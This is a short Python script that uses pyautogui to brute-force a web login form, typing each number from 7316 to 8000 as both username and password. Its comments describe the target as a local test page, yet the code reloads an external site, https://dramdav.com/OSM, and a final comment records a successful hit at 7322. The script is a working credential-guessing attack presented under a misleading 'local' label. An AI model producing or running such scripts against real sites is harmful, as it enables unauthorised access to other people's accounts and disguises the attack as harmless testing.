import pyautogui
import time

START = 7316
END = 8000



# Make sure the browser is already on:
# http://127.0.0.1:8000

for number in range(START, END + 1):

    value = str(number)

    print("Testing:", value)
    pyautogui.click(701,1063)

    # Username
    pyautogui.click(954,315)
    pyautogui.hotkey("ctrl", "a")
    pyautogui.write(value)

    # Password
    pyautogui.click(1090,394)
    pyautogui.hotkey("ctrl", "a")
    pyautogui.write(value)

    # Submit
    pyautogui.click(1040,481)

    # Wait for the local page to respond
    time.sleep(3)

    # IMPORTANT:
    # Instead of Alt+Left, reload the local login page.
    pyautogui.hotkey("ctrl", "l")
    pyautogui.write("https://dramdav.com/OSM")
    pyautogui.press("enter")
    time.sleep(0.3)
    pyautogui.click(701,1063)

print("Finished testing 7316–8000.")

# program succesfull
# Result of the program : 7322